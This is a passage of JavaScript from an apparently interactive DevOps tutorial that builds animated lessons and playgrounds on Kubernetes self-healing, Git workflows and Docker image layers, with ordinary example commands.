    '<label class="ctl"><span>Canary traffic <b id="v-pct">'+p.pct+'%</b></span><input type="range" id="c-pct" data-k="pct" min="5" max="100" step="5" value="'+p.pct+'"></label>'+
    '<button class="btn run" type="button" data-act="run" id="c-run"'+(p.running?' disabled':'')+'>Run pipeline</button><p class="msg" id="pgmsg">Press Run to start a pipeline with these settings.</p>'},
   set:function(p,k,v){p[k]=v},
   act:function(p,a){
     if(a!=='run'||p.running)return;
     clearTimers();p.running=true;var F=ciFrames(p),i=0;
     $('#c-run').disabled=true;$('#pgmsg').textContent='Running…';
     (function tick(){
       p.scene=F[i];renderStage();i++;
       if(i<F.length)later(tick,900);
       else{p.running=false;var b=$('#c-run');if(b)b.disabled=false;var mg=$('#pgmsg');
         if(mg)mg.textContent=p.broken?'Stopped at Test. Nothing reached users.':(p.bug?'Rolled back. The bug reached '+(p.pct*6/100).toFixed(1)+'% of requests.':'Released to everyone.')}
     })();
   }
  }
});

/* =========================================================
   LESSON 3: Kubernetes self-healing
   ========================================================= */
function readyCount(s){return s.pods.filter(function(p){return p.s==='run'&&s.nodes[p.n]}).length}
function k8sMetrics(s){
  var r=readyCount(s),up=s.nodes.filter(Boolean).length;
  return [['Desired',String(s.desired),'ok'],['Ready',r+'/'+s.desired,r<s.desired?'warn':'ok'],['Nodes up',up+'/3',up<3?'warn':'ok'],['Restarts',String(s.restarts),s.restarts>0?'warn':'ok']];
}
function drawK8s(s){
  IOY=64;
  var q=Qnew(),o='',i,ready=readyCount(s),names=['node-a','node-b','node-c'];
  var cp=P(9.9,0.1,0);
  Qadd(q,9,-0.8,plat(9,-0.8,1.8,1.8,'ok')+'<g>'+bill('gear',9.9,0.1,6,44,{spin:true})+'</g>');
  o+=card(520,46,'control plane',['desired '+s.desired+' · ready '+ready],ready<s.desired?'wait':'ok',190)+leader(520,70,cp[0],cp[1]-52);
  if(ready<s.desired)o+=chip(520,92,'reconciling','c-queue');
  for(i=0;i<3;i++){
    var nx=0.2+i*4.4,ny=3.2,dead=!s.nodes[i],g=plat(nx,ny,3.9,3.9,dead?'bad':'ok',dead),lp=P(nx,ny+3.9,0);
    var list=s.pods.filter(function(p){return p.n===i}),items=[];
    list.forEach(function(p,j){
      var one=list.length===1,px=one?nx+1.3:nx+0.8+(j%2)*1.7,py=one?ny+1.4:ny+0.9+Math.floor(j/2)*1.1,pal=p.s==='crash'?'red':(p.s==='wait'?'amber':'green');
      var pg=ibox(px,py,5,1.3,0.8,15,pal,{glow:dead?null:(p.s==='crash'?'rgba(255,95,109,.55)':'rgba(255,138,31,.45)')});
      var tp=P(px+0.65,py+0.4,21);
      pg+=T(tp[0],tp[1]-12,'web-'+p.id+(p.v!=='v1'?' '+p.v:'')+(p.s==='crash'?' !':''),'lbl xs','middle');
      if(p.s==='crash'&&!reduce)pg='<g><animateTransform attributeName="transform" type="translate" values="0 0;-2 0;2 0;0 0" dur=".4s" repeatCount="indefinite"/>'+pg+'</g>';
      if(p.s==='wait'&&!reduce)pg='<g><animate attributeName="opacity" values="1;.4;1" dur="1.1s" repeatCount="indefinite"/>'+pg+'</g>';
      items.push({d:px+py,s:'<g opacity="'+(dead?0.5:1)+'">'+pg+'</g>'});
    });
    items.sort(function(a,b){return a.d-b.d});items.forEach(function(it){g+=it.s});
    g+=T(lp[0]-8,lp[1]+8,names[i]+' · '+(dead?'down':'up'),'lbl xs','end');
    if(dead)g+=xmark(nx+1.95,ny+1.95,10);
    Qadd(q,nx,ny,g);
  }
  return o+Qflush(q);
}
function K(nodes,pods,desired,restarts){return {nodes:nodes,pods:pods.map(function(p){return {n:p[0],v:p[1],s:p[2],id:p[3]}}),desired:desired,restarts:restarts}}
function leastNode(p){var best=-1,bc=1e9;for(var i=0;i<3;i++){if(!p.nodes[i])continue;var c=p.pods.filter(function(x){return x.n===i}).length;if(c<bc){bc=c;best=i}}return best}
function kmsg(t){var e=$('#pgmsg');if(e)e.textContent=t}
LESSONS.push({
  id:'kubernetes',icon:'pod',parts:[["gear", {}, "Control plane", "The brain. Compares desired and actual state."], ["server", {}, "Node", "A machine that runs pods."], ["pod", {}, "Pod", "One running copy of your app."], ["pod", {"f": "f-bad"}, "Crashed pod", "Kubernetes replaces it automatically."]],name:'Kubernetes self-healing',
  blurb:'You tell Kubernetes how many copies of an app you want. It keeps comparing that desired state with reality and fixes the difference. Break things and watch it repair them.',
  legend:[['c-ok','running'],['c-bad','crashed'],['c-wait','starting or rescheduling'],['c-idle','node down']],
  draw:drawK8s,metrics:k8sMetrics,
  steps:[
   {label:'Desired',tag:'SETUP',title:'You declare, Kubernetes reconciles',
    text:'A Deployment says "I want 3 replicas of web". The scheduler places the three pods on different nodes. Nothing in this setup tells Kubernetes how to keep them running. It only knows the target.',
    idea:'Declarative means you describe the end state. A controller loop works out the steps.',scene:K([1,1,1],[[0,'v1','run',1],[1,'v1','run',2],[2,'v1','run',3]],3,0)},
   {label:'Crash',tag:'FAIL',title:'A container crashes',
    text:'The app in web-2 hits an out-of-memory error and exits. Ready drops to 2 of 3, the Service stops sending traffic to that pod, and the control plane notices the gap between desired and actual.',
    idea:'Readiness decides whether a pod receives traffic. A crashed pod is removed from the Service immediately.',scene:K([1,1,1],[[0,'v1','run',1],[1,'v1','crash',2],[2,'v1','run',3]],3,0)},
   {label:'Restart',tag:'HEAL',title:'The kubelet restarts it',
    text:'The kubelet on node-b restarts the container in place. After a few seconds web-2 passes its readiness probe and traffic returns. The restart counter goes up so you can spot a pod that keeps crashing.',
    idea:'Repeated crashes use exponential back-off, shown as CrashLoopBackOff. Check logs and the last exit code.',scene:K([1,1,1],[[0,'v1','run',1],[1,'v1','run',2],[2,'v1','run',3]],3,1)},
   {label:'Node lost',tag:'FAIL',title:'A whole node goes down',
    text:'node-c loses power. Its pod web-3 is gone and Ready drops to 2 of 3. Kubernetes waits a short grace period in case the node comes back, then treats the pod as lost.',
    idea:'Spreading replicas across nodes (and zones) is what turns one failed machine into a non-event.',scene:K([1,1,0],[[0,'v1','run',1],[1,'v1','run',2],[2,'v1','wait',3]],3,1)},
   {label:'Reschedule',tag:'HEAL',title:'Pods are placed on healthy nodes',
    text:'The controller creates a replacement pod, web-4, and the scheduler puts it on node-a, a node with room. You are back at 3 of 3 without anyone logging in.',
    idea:'Pods are disposable. They are replaced, never repaired, which is why state belongs in volumes or databases.',scene:K([1,1,0],[[0,'v1','run',1],[1,'v1','run',2],[0,'v1','run',4]],3,1)},
   {label:'Scale',tag:'SCALE',title:'Scaling is changing one number',
    text:'node-c is repaired and you change replicas from 3 to 6. The scheduler spreads the new pods so every node carries two. A HorizontalPodAutoscaler can change that number for you based on CPU.',
    idea:'kubectl scale deploy/web --replicas=6 edits the desired state. The loop does the rest.',scene:K([1,1,1],[[0,'v1','run',1],[1,'v1','run',2],[2,'v1','run',5],[0,'v1','run',4],[1,'v1','run',6],[2,'v1','run',7]],6,1)},
   {label:'Rollout',tag:'RELEASE',title:'A rolling update swaps pods gradually',
    text:'You ship v2. Kubernetes starts a v2 pod, waits until it is ready, then stops a v1 pod, and repeats. At most one pod is unavailable at a time, so users never see downtime. A bad v2 that never becomes ready stops the rollout.',
    idea:'kubectl rollout undo deploy/web returns to the previous version if v2 misbehaves.',scene:K([1,1,1],[[0,'v2','run',8],[1,'v2','run',9],[2,'v2','wait',10],[0,'v1','run',4],[1,'v1','run',6],[2,'v1','run',7]],6,1)},
   {label:'Try it',tag:'PLAY',title:'Break the cluster',pg:true,
    text:'Kill pods and nodes, change the replica count and start a rollout. After every action, watch Ready fall below Desired and then recover on its own.',
    idea:'Kill two nodes in a row. With one node left the pods all pack onto it, and nothing is lost.'}
  ],
  pg:{
   init:function(){return {nodes:[1,1,1],pods:[{n:0,v:'v1',s:'run',id:1},{n:1,v:'v1',s:'run',id:2},{n:2,v:'v1',s:'run',id:3}],desired:3,restarts:0,nextId:4}},
   scene:function(p){return p},
   fmt:{desired:function(v){return String(v)}},
   controls:function(p){return '<label class="ctl"><span>Replicas <b id="v-desired">'+p.desired+'</b></span><input type="range" id="c-desired" data-k="desired" min="1" max="8" step="1" value="'+p.desired+'"></label>'+
    '<button class="btn" type="button" data-act="pod">Crash a pod</button><button class="btn" type="button" data-act="node">Kill a node</button><button class="btn" type="button" data-act="repair">Repair nodes</button><button class="btn run" type="button" data-act="roll">Roll out v2</button><p class="msg" id="pgmsg">Try an action and watch the Ready counter.</p>'},
   set:function(p,k,v){
     if(k!=='desired')return;
     while(p.pods.length<v){var n=leastNode(p);p.pods.push({n:n,v:p.pods.length&&p.pods[0].v==='v2'?'v2':'v1',s:'run',id:p.nextId++})}
     while(p.pods.length>v)p.pods.pop();
     p.desired=v;kmsg('Replica count changed to '+v+'. The scheduler places or removes pods to match.');
   },
   act:function(p,a){
     var i;
     if(a==='pod'){
       var run=p.pods.filter(function(x){return x.s==='run'&&p.nodes[x.n]});
       if(!run.length){kmsg('No running pod to crash.');return}
       var pd=run[Math.floor(Math.random()*run.length)];pd.s='crash';
       kmsg('web-'+pd.id+' crashed. The kubelet restarts the container in place.');renderStage();
       later(1000,function(){if(pd.s==='crash'&&p.nodes[pd.n]&&p.pods.indexOf(pd)>-1){pd.s='run';p.restarts++;kmsg('web-'+pd.id+' restarted and is ready again.');renderStage()}});
     }else if(a==='node'){
       var alive=[];p.nodes.forEach(function(v,j){if(v)alive.push(j)});
       if(alive.length<2){kmsg('Only one node is left. Repair nodes first.');return}
       var d=alive[Math.floor(Math.random()*alive.length)];p.nodes[d]=0;
       p.pods.forEach(function(x){if(x.n===d)x.s='wait'});
       kmsg('node-'+'abc'[d]+' is down. Its pods are lost and will be rescheduled.');renderStage();
       later(1500,function(){
         var moved=0;
         p.pods.forEach(function(x){if(!p.nodes[x.n]){x.n=leastNode(p);x.s='run';x.id=p.nextId++;moved++}});
         if(moved)kmsg(moved+' pod'+(moved>1?'s':'')+' recreated on healthy nodes.');renderStage();
       });
     }else if(a==='repair'){
       p.nodes=[1,1,1];kmsg('All nodes are back. Existing pods stay where they are.');renderStage();
     }else if(a==='roll'){
       var list=p.pods.filter(function(x){return x.v==='v1'});
       if(!list.length){kmsg('Everything already runs v2.');return}
       kmsg('Rolling out v2, one pod at a time…');
       list.forEach(function(x,k){
         later(k*1000,function(){if(p.pods.indexOf(x)<0)return;x.v='v2';x.s='wait';renderStage()});
         later(k*1000+550,function(){if(p.pods.indexOf(x)<0)return;if(x.s==='wait'&&p.nodes[x.n])x.s='run';renderStage();if(k===list.length-1)kmsg('Rollout complete. Every pod runs v2.')});
       });
     }
   }
  }
});

/* =========================================================
   UI
   ========================================================= */
/* ---------- NEW LESSONS: Git, Docker, EC2, S3 ---------- */

/* ===== Git ===== */
function gitReach(cs,i,set){set=set||{};if(i<0||set[i])return set;set[i]=1;cs[i].p.forEach(function(q){gitReach(cs,q,set)});return set}
function GC(h,l,p,k){return {h:h,l:l,p:p||[],k:k||''}}
function gz(wd,st,repo,rem){return {wd:wd,st:st,repo:repo,rem:rem}}
function gs(z,arrow,c,tags,m){return {z:z,arrow:arrow,c:c,tags:tags,m:m}}
function gmt(branch,commits,ahead,tree,ts){return [['Branch',branch,'n'],['Commits',String(commits),'n'],['Ahead of remote',String(ahead),ahead?'warn':'ok'],['Working tree',tree,ts||'ok']]}
function drawGit(s){
  IOY=96;
  var q=Qnew(),o='',i,names=['Working dir','Staging','Local repo','Remote'],cmd=['add','commit','push'],zic=['folder','clipboard','db','cloud'];
  var content=[s.z.wd,s.z.st,[s.z.repo],[s.z.rem]],cen=[];
  for(i=0;i<4;i++){var d=-7.2+i*4.8,cx=(6.4+d)/2,cy=(6.4-d)/2;cen.push([cx,cy])}
  for(i=0;i<3;i++){
    var a=[cen[i],cen[i+1]],on=s.arrow===i;
    o+=pipe(a,on?'flow':null);
    var mp=P((cen[i][0]+cen[i+1][0])/2,(cen[i][1]+cen[i+1][1])/2,0);
    o+=T(mp[0],mp[1]+18,cmd[i],'lbl xs','middle');
    if(on)o+=packet(pipeD(a),1.2,0,'c-req');
  }
  for(i=0;i<4;i++){
    var cx2=cen[i][0],cy2=cen[i][1],g=plat(cx2-1.1,cy2-1.1,2.2,2.2,i===3?'run':'idle');
    var fl=content[i].slice(0,3);
    fl.forEach(function(t,j){g+=ibox(cx2-0.8+j*0.55,cy2-0.5+j*0.2,5,0.5,0.5,6+j*2,i===2?'teal':(i===3?'blue':'amber'))});
    var tp=P(cx2,cy2,14);
    g+=ic(zic[i],tp[0]-16,tp[1]-30,32);
    var cp=P(cx2,cy2,0);
    var lines=content[i].slice(0,3).map(function(t){return t.length>13?t.slice(0,12)+'…':t});
    var chh=22+lines.length*14;
    g+=card(cp[0],cp[1]-64-chh/2+20,names[i],lines,i===3?'run':'idle',106);
    Qadd(q,cx2,cy2,g);
  }
  o+=Qflush(q);
  var n=s.c.length,dx=n>1?Math.min(70,540/(n-1)):0;
  function X(k){return 50+k*dx}
  function Y(l){return l?352:296}
  s.c.forEach(function(c,k){c.p.forEach(function(pp){
    var a=s.c[pp];
    if(a.l===c.l)o+='<path d="M'+X(pp)+','+Y(a.l)+' L'+X(k)+','+Y(c.l)+'" class="ln"/>';
    else o+='<path d="M'+X(pp)+','+Y(a.l)+' C'+(X(pp)+dx*0.6)+','+Y(a.l)+' '+(X(k)-dx*0.6)+','+Y(c.l)+' '+X(k)+','+Y(c.l)+'" class="ln"/>';
  })});
  s.c.forEach(function(c,k){
    var cls=c.k==='new'?'st-run':(c.k==='merge'?'st-pass':(c.k==='revert'?'st-fail':'')),g2='';
    if(c.k==='new'&&!reduce)g2+='<circle cx="'+X(k)+'" cy="'+Y(c.l)+'" r="16" fill="none" stroke="var(--req)" stroke-width="2.5"><animate attributeName="r" values="16;30" dur="1.3s" repeatCount="indefinite"/><animate attributeName="opacity" values=".9;0" dur="1.3s" repeatCount="indefinite"/></circle>';
    g2+='<circle cx="'+X(k)+'" cy="'+Y(c.l)+'" r="16" class="bx '+cls+'"/>'+T(X(k),Y(c.l)+4,c.h,'lbl xs','middle');
    o+=pop(g2);
  });
  var stack={},tl='',tc='';
  s.tags.forEach(function(t){
    var c=s.c[t.c],side=t.s||(/^feature/.test(t.t)?'down':'up'),key=t.c+side,k=stack[key]||0;stack[key]=k+1;
    var cy=side==='up'?Y(c.l)-36-k*30:Y(c.l)+34+k*30,txt=(t.head?'HEAD → ':'')+t.t,cw=Math.round(txt.length*8+26),cx=clamp(X(t.c),cw/2+6,640-cw/2-6);
    tl+='<path d="M'+X(t.c)+','+(side==='up'?Y(c.l)-17:Y(c.l)+17)+' L'+X(t.c)+','+(side==='up'?cy+14:cy-14)+'" class="ln" style="stroke-width:1.6"/>';
    tc+=chip(cx,cy,txt,null,!!t.remote);
  });
  return o+tl+tc;
}
function gitStatic(){
  var A=function(){return GC('a1f',0)},B=function(){return GC('b2c',0,[0])},C=function(k){return GC('c3d',0,[1],k)};
  var mainHead=function(c){return {c:c,t:'main',head:1}},org=function(c){return {c:c,t:'origin/main',remote:1}};
  return [
   gs(gz(['app.py','(edited)'],[],'2 commits','2 commits'),-1,[A(),B()],[mainHead(1),org(1)],gmt('main',2,0,'modified','warn')),
   gs(gz(['app.py'],['app.py','(staged)'],'2 commits','2 commits'),0,[A(),B()],[mainHead(1),org(1)],gmt('main',2,0,'staged','warn')),
   gs(gz(['app.py'],[],'3 commits','2 commits'),1,[A(),B(),C('new')],[mainHead(2),org(1)],gmt('main',3,1,'clean')),
   gs(gz(['app.py'],[],'3 commits','3 commits'),2,[A(),B(),C()],[mainHead(2),org(2)],gmt('main',3,0,'clean')),
   gs(gz(['app.py'],[],'5 commits','3 commits'),-1,[A(),B(),C(),GC('f4a',1,[2]),GC('f5b',1,[3],'new')],[{c:2,t:'main'},org(2),{c:4,t:'feature/login',head:1}],gmt('feature/login',5,2,'clean')),
   gs(gz(['app.py'],[],'6 commits','3 commits'),-1,[A(),B(),C(),GC('f4a',1,[2]),GC('f5b',1,[3]),GC('9ab',0,[2,4],'merge')],[mainHead(5),org(2),{c:4,t:'feature/login'}],gmt('main',6,3,'clean')),
   gs(gz(['app.py'],[],'5 commits','4 commits'),-1,[A(),B(),C(),GC('d4e',0,[2]),GC('e5f',0,[3],'revert')],[mainHead(4),org(3)],gmt('main',5,1,'clean'))
  ];
}
var GIT_HASH=['c3d','d4e','e5f','f6a','a7b','b8c','c9d','d0e','e1f','f2a','a3b','b4c'];
function gitInit(){return {c:[GC('a1f',0),GC('b2c',0,[0])],tips:{main:1,feature:-1},cur:'main',pushed:1,arrow:-1}}
function gitScene(p){
  var cs=p.c,all={},k;
  ['main','feature'].forEach(function(b){if(p.tips[b]>-1)gitReach(cs,p.tips[b],all)});
  var rp=gitReach(cs,p.pushed,{}),ahead=0;
  for(k in all)if(!rp[k])ahead++;
  var tags=[{c:p.tips.main,t:'main',head:p.cur==='main'},{c:p.pushed,t:'origin/main',remote:1}];
  if(p.tips.feature>-1)tags.push({c:p.tips.feature,t:'feature/login',head:p.cur==='feature'});
  return {z:gz(['app.py'],[],cs.length+' commits',Object.keys(rp).length+' commits'),arrow:p.arrow,c:cs,tags:tags,m:gmt(p.cur==='main'?'main':'feature/login',cs.length,ahead,'clean')};
}
(function(){
  var G=gitStatic();
  LESSONS.push({
    id:'git',icon:'branch',parts:[["folder", {}, "Working directory", "The files you edit."], ["clipboard", {}, "Staging area", "What goes into the next commit."], ["db", {}, "Local repository", "Full history on your machine."], ["cloud", {}, "Remote", "The shared copy, for example GitHub."], ["commit", {}, "Commit", "A saved snapshot."], ["branch", {}, "Branch", "A movable label on a line of work."]],group:'Code',name:'Git',
    blurb:'Follow a change through the working directory, staging area and local repository to the remote, then branch, merge and undo with a live commit graph.',
    legend:[['c-run','new commit'],['c-ok','merge commit'],['c-bad','revert commit'],['c-idle','dashed label = remote']],
    draw:drawGit,metrics:function(s){return s.m},
    steps:[
     {label:'Edit',tag:'SETUP',title:'Your files live in three places',text:'You edited app.py in your working directory. Git does not track that change yet. A commit is built in two moves: stage the changes you want, then commit them.',idea:'The staging area lets you build a commit from only the changes you choose.',scene:G[0]},
     {label:'Stage',tag:'ADD',title:'git add stages a change',text:'git add copies the edited file into the staging area. Nothing is saved to history yet, and you can still unstage it.',idea:'git status always tells you which of the three places each file is in.',scene:G[1]},
     {label:'Commit',tag:'COMMIT',title:'git commit saves a snapshot',text:'git commit turns what is staged into a commit: a snapshot with a hash, an author, a message and a pointer to its parent. Your local history now has 3 commits, one more than the remote.',idea:'A commit is a full snapshot, not a diff. Git stores it efficiently by sharing unchanged files.',scene:G[2]},
     {label:'Push',tag:'PUSH',title:'git push shares your commits',text:'git push sends your new commits to the remote so teammates can pull them. The origin/main label moves to your latest commit.',idea:'Until you push, your commits exist only on your machine.',scene:G[3]},
     {label:'Branch',tag:'BRANCH',title:'Branches are cheap pointers',text:'git switch -c feature/login creates a branch at your current commit and moves HEAD to it. After two commits on it, main has not moved. A branch is just a movable label on a commit.',idea:'Branch freely. Creating a branch copies nothing; it only adds a pointer.',scene:G[4]},
     {label:'Merge',tag:'MERGE',title:'Merge joins two histories',text:'Back on main, git merge feature/login creates a merge commit with two parents. Both lines of history are kept.',idea:'If main has not moved, Git can fast-forward and skip the merge commit. Use --no-ff to always record one.',scene:G[5]},
     {label:'Undo',tag:'UNDO',title:'Undo safely with revert',text:'Commit d4e was already pushed and turned out to be bad. git revert d4e adds a new commit that undoes it. History is preserved, so teammates who already pulled are not affected.',idea:'git reset rewrites history, so use it on local work only. Use git revert on anything you have shared.',scene:G[6]},
     {label:'Try it',tag:'PLAY',title:'Build your own history',pg:true,text:'Commit, branch, merge, revert and push in any order. Watch the commit graph, the branch labels and the Ahead of remote counter change.',idea:'Make two commits on feature, one on main, then merge. Then revert the last commit.'}
    ],
    pg:{
     init:gitInit,scene:gitScene,
     controls:function(){return '<button class="btn" type="button" data-act="commit">Commit</button><button class="btn" type="button" data-act="branch">New branch / switch</button><button class="btn" type="button" data-act="merge">Merge feature into main</button><button class="btn" type="button" data-act="revert">Revert last commit</button><button class="btn run" type="button" data-act="push">Push</button><button class="btn" type="button" data-act="reset">Reset</button><p class="msg" id="pgmsg">Start with Commit, then create a branch.</p>'},
     set:function(){},
     act:function(p,a){
       var cs=p.c,idx;
       cs.forEach(function(c){if(c.k==='new')c.k=''});
       p.arrow=-1;
       function add(k,l,par){if(cs.length>=12){kmsg('The graph is full. Press Reset.');return -1}cs.push(GC(GIT_HASH[cs.length%GIT_HASH.length],l,par,k));return cs.length-1}
       if(a==='commit'){
         idx=add('new',p.cur==='main'?0:1,[p.tips[p.cur]]);
         if(idx>-1){p.tips[p.cur]=idx;p.arrow=1;kmsg('Committed on '+(p.cur==='main'?'main':'feature/login')+'. The branch label moved forward.')}
       }else if(a==='branch'){
         if(p.tips.feature===-1){p.tips.feature=p.tips[p.cur];p.cur='feature';kmsg('Created feature/login at the current commit and switched to it.')}
         else{p.cur=p.cur==='main'?'feature':'main';kmsg('Switched to '+(p.cur==='main'?'main':'feature/login')+'. New commits go on this branch.')}
       }else if(a==='merge'){
         if(p.tips.feature===-1){kmsg('Create the feature branch first.')}
         else if(gitReach(cs,p.tips.main)[p.tips.feature]){kmsg('Already up to date. Commit on feature first.')}
         else{idx=add('merge',0,[p.tips.main,p.tips.feature]);if(idx>-1){p.tips.main=idx;p.cur='main';kmsg('Merged feature/login into main with a merge commit.')}}
       }else if(a==='revert'){
         var tip=p.tips[p.cur];
         if(!cs[tip].p.length){kmsg('Nothing to revert yet.')}
         else{idx=add('revert',p.cur==='main'?0:1,[tip]);if(idx>-1){p.tips[p.cur]=idx;kmsg('Added a revert commit. The old commit stays in history.')}}
       }else if(a==='push'){
         p.pushed=p.tips.main;p.arrow=2;kmsg('Pushed main. origin/main now points at your latest main commit.');
       }else if(a==='reset'){
         var f=gitInit();for(var key in f)p[key]=f[key];kmsg('History reset.');
       }
     }
    }
  });
})();

/* ===== Docker ===== */
var DF=['FROM node:20-slim','WORKDIR /app','COPY package*.json ./','RUN npm ci','COPY . .','CMD ["node","app.js"]'];
function dmt(size,layers,ctrs,build,ss){return [['Image size',size,ss||'n'],['Layers',layers,'n'],['Containers',ctrs,'n'],['Build time',build,'n']]}
function drawDocker(s){
  IOY=92;
  var o='',i,q=Qnew();
  var d=box(16,16,176,178,'bx pad',10)+T(30,38,'Dockerfile','lbl xs')+ic('file',150,20,28,{t:'doc'});
  DF.forEach(function(t,k){
    var y=62+k*21;
    if(s.hl.indexOf(k)>-1)d+='<rect x="22" y="'+(y-14)+'" width="164" height="19" rx="4" fill="rgba(63,143,208,.15)" stroke="var(--req)" stroke-width="1.2"/>';
    d+=T(30,y,t.length>21?t.slice(0,20)+'…':t,'lbl sm');
  });
  o+=pop(d);
  var L=s.layers,stMap={'':'blue','n':'teal','ok':'green','warn':'amber','bad':'red','pending':'grey'};
  if(L.length){
    var sp=P(3.2,5.2,0);
    o+=pipe([[4.9,5.4],[7.2,5.4],[7.2,3.4],[8.2,3.4]],s.reg?'flow':null);
    var g=plat(1.9,3.9,3,3,'idle');
    L.forEach(function(l,k){g+=ibox(2.3,4.3,5+k*14,2.2,2.2,12,stMap[l[2]]||'metal',{glow:l[2]==='n'?'rgba(255,138,31,.5)':null})});
    Qadd(q,1.9,3.9,g);
    L.forEach(function(l,k){
      var lp=P(4.5,5.4,5+k*14+6),nm=l[0].length>13?l[0].slice(0,12)+'…':l[0];
      o+=leader(lp[0]+22,lp[1],lp[0]+38,lp[1],'#ff8a1f')+T(lp[0]+42,lp[1]+4,nm+'  '+l[1],'lbl sm');
    });
    var topZ=5+(L.length-1)*14+12,tp=P(3.4,5.0,topZ);
    if(s.tag)o+=chip(tp[0],tp[1]-34,s.tag);
    var bp=P(3.4,6.9,0);o+=T(bp[0],bp[1]+16,'read-only layers','lbl sm','middle');
  }
  var tot=s.n+s.gone;
  if(s.reg){
    var reg=[[9.2,-2.4],[8.9,3.6]];
    Qadd(q,9.2,-2.4,plat(9.2,-2.4,2.2,2.2,'run')+bill('cloud',10.3,-1.3,6,50));
    var rp=P(10.3,-1.3,0);o+=T(rp[0],rp[1]+34,'registry','lbl xs','middle')+chip(rp[0],rp[1]+60,'app:1.1');
    Qadd(q,8.9,3.6,plat(8.9,3.6,2.4,2.4,s.reg===2?'ok':'idle')+rack(9.4,4.1,s.reg===2?'ok':'warm'));
    var bp2=P(10.1,6.0,0);o+=T(bp2[0],bp2[1]+16,'server B','lbl xs','middle');
    o+=pipe([[7.2,3.4],[7.2,-1.3],[9.2,-1.3]],'flow')+packet(pipeD([[7.2,3.4],[7.2,-1.3],[9.2,-1.3]]),1.8,0,'c-req');
    if(s.reg===2){o+=pipe([[10.3,0.6],[10.3,3.6]],'flow')+packet(pipeD([[10.3,0.6],[10.3,3.6]]),1.2,0,'c-res')+chip(bp2[0],bp2[1]+44,'running','c-res')}
  }else if(!tot){
    Qadd(q,8.2,1.6,plat(8.2,1.6,2.8,3.4,'idle')+rack(8.8,2.3,'idle'));var ep=P(9.6,5.0,0);o+=T(ep[0],ep[1]+16,'docker host','lbl xs','middle')+pipe([[7.2,3.4],[8.2,3.4]],null);
  }else if(tot){
    var hx=8.2,hy=1.6,hh=Math.max(3.4,tot*0.95+0.8),g2=plat(hx,hy,2.8,hh,'ok');
    for(i=0;i<tot;i++){
      var gone=i<s.gone;
      g2+=ibox(hx+0.4,hy+0.4+i*0.95,5,2.0,0.8,11,gone?'grey':'teal',{op:gone?.45:1,glow:gone?null:'rgba(255,138,31,.4)'});
    }
    Qadd(q,hx,hy,g2);
    o+=pipe([[7.2,3.4],[7.2,hy+hh/2],[hx,hy+hh/2]],'flow');
    var hp=P(hx+1.4,hy+hh,0);o+=T(hp[0],hp[1]+16,'host · '+s.n+' running','lbl xs','middle');
    if(s.port)o+=chip(538,34,'host :8080 → :3000');
    if(s.vol){var vp=P(hx+3.6,hy+hh/2,6);o+=pipe([[hx+2.8,hy+hh/2],[hx+3.6,hy+hh/2]]);Qadd(q,hx+3.2,hy+hh/2-0.4,bill('disk',hx+3.7,hy+hh/2,6,36));o+=T(vp[0],vp[1]+16,'volume','lbl sm','middle')}
  }
  o=Qflush(q)+o;
  if(s.cmd){
    o+='<rect x="16" y="350" width="608" height="24" rx="6" class="term"/>'+T(30,367,'$ '+s.cmd,'tl');
    o+='<rect x="'+Math.round(30+(s.cmd.length+2)*7.25+5)+'" y="355" width="7" height="13" fill="#6ee7a8">'+(reduce?'':'<animate attributeName="opacity" values="1;0;1" dur="1s" repeatCount="indefinite"/>')+'</rect>';
  }
  return o;
}
function dl(st){return [['node:20-slim','240 MB',st[0]],['WORKDIR','0 B',st[1]],['package.json','1 MB',st[2]],['npm ci','110 MB',st[3]],['app code','5 MB',st[4]]]}
function fmtMB(mb){return mb>=1000?(mb/1000).toFixed(2)+' GB':mb+' MB'}
function dockerScene(p){
  var base=p.slim?240:1100,deps=p.multi?45:110,total=base+1+deps+5;
  return {hl:[],layers:[[p.slim?'node:20-slim':'node:20',fmtMB(base),''],['WORKDIR','0 B',''],['package.json','1 MB',''],[p.multi?'deps (prod)':'npm ci',fmtMB(deps),''],['app code','5 MB','']],tag:'app:1.1',n:p.n,gone:0,port:false,vol:false,reg:0,cmd:'docker compose up --scale web='+p.n,
    m:[['Image size',fmtMB(total),total>800?'warn':'ok'],['Containers',String(p.n),'n'],['Disk used',fmtMB(total+p.n*2),'ok'],['As VMs','≈ '+(p.n*2)+' GB','warn']]};
}
LESSONS.push({
  id:'docker',icon:'container',parts:[["file", {"t": "doc"}, "Dockerfile", "The recipe for an image."], ["layers", {}, "Image", "Read-only layers stacked from the recipe."], ["container", {}, "Container", "A running instance of an image."], ["cloud", {}, "Registry", "Where images are stored and shared."], ["server", {}, "Host", "The machine that runs containers."], ["disk", {}, "Volume", "Storage that survives a container."]],group:'Containers',name:'Docker',
  blurb:'See how a Dockerfile becomes layers, why builds are cached, how containers share an image, and how volumes and registries fit in.',
  legend:[['c-run','new layer'],['c-ok','cached layer or running container'],['c-wait','rebuilt layer'],['c-queue','writable layer']],
  draw:drawDocker,metrics:function(s){return s.m},
  steps:[
   {label:'Dockerfile',tag:'SETUP',title:'A Dockerfile is a recipe',text:'A Dockerfile lists the steps to build an image: start from a base image, copy files in, install dependencies and say what to run. Each instruction becomes one read-only layer.',idea:'FROM picks the base. RUN, COPY and ADD each create a layer. CMD only records the default command.',
    scene:{hl:[],layers:[],tag:'',n:0,gone:0,port:false,vol:false,reg:0,cmd:'',m:dmt('—','0','0','—')}},
   {label:'Build',tag:'BUILD',title:'Build stacks the layers into an image',text:'docker build runs the instructions in order and stacks the results into an image tagged app:1.0. The five layers add up to about 356 MB, most of it the base image.',idea:'An image is a stack of read-only layers plus metadata. It does not run by itself.',
    scene:{hl:[],layers:dl(['new','new','new','new','new']),tag:'app:1.0',n:0,gone:0,port:false,vol:false,reg:0,cmd:'docker build -t app:1.0 .',m:dmt('356 MB','5','0','58 s')}},
   {label:'Cache',tag:'CACHE',title:'Unchanged layers come from cache',text:'You change one line of application code and build again. Docker reuses the four unchanged layers and rebuilds only the last one, so the build takes seconds. This is why package.json is copied before the source code.',idea:'Order instructions from least to most frequently changed to get the best cache hits.',
    scene:{hl:[4],layers:dl(['cached','cached','cached','cached','dirty']),tag:'app:1.1',n:0,gone:0,port:false,vol:false,reg:0,cmd:'docker build -t app:1.1 .',m:dmt('356 MB','5','0','3 s','ok')}},
   {label:'Run',tag:'RUN',title:'A container is a running image',text:'docker run starts a container from the image. Docker adds a thin writable layer on top and publishes container port 3000 on host port 8080. The image itself never changes.',idea:'Many containers can run from one image. They share the read-only layers.',
